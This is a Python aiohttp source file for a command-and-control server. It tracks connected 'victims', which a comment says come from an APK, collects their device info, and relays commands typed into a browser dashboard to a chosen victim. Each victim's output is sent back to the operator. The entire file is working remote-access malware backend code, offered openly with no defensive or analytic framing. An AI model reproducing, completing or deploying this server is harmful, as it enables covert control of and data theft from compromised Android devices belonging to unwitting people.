import asyncio, json, uuid
from aiohttp import web
import aiohttp

victims = {}  # uuid -> {"ws": ws, "info": {}}

async def ws_handler(request):
    ws = web.WebSocketResponse()
    await ws.prepare(request)

    vid = str(uuid.uuid4())[:8]
    victims[vid] = {"ws": ws, "info": {}}
    print(f"[+] Victim connected: {vid}")

    async for msg in ws:
        if msg.type == aiohttp.WSMsgType.TEXT:
            data = json.loads(msg.data)
            if data.get("type") == "info":
                victims[vid]["info"] = data
            elif data.get("type") == "response":
                # forward response to dashboard
                for dws in dashboard_clients:
                    await dws.send_json({
                        "vid": vid,
                        "type": "response",
                        "data": data.get("data")
                    })
        elif msg.type == aiohttp.WSMsgType.ERROR:
            break

    del victims[vid]
    print(f"[-] Victim disconnected: {vid}")
    return ws

dashboard_clients = set()

async def dashboard_ws(request):
    ws = web.WebSocketResponse()
    await ws.prepare(request)
    dashboard_clients.add(ws)

    # send current victim list
    await ws.send_json({
        "type": "victims",
        "data": {v: victims[v]["info"] for v in victims}
    })

    async for msg in ws:
        if msg.type == aiohttp.WSMsgType.TEXT:
            data = json.loads(msg.data)
            vid = data.get("vid")
            cmd = data.get("cmd")
            if vid in victims:
                await victims[vid]["ws"].send_json({"cmd": cmd})

    dashboard_clients.discard(ws)
    return ws

async def serve_dashboard(request):
    with open("index.html") as f:
        return web.Response(text=f.read(), content_type="text/html")

app = web.Application()
app.router.add_get("/",          serve_dashboard)
app.router.add_get("/victim",    ws_handler)      # APK connects here
app.router.add_get("/dashboard", dashboard_ws)    # browser connects here

web.run_app(app, host="0.0.0.0", port=8080)
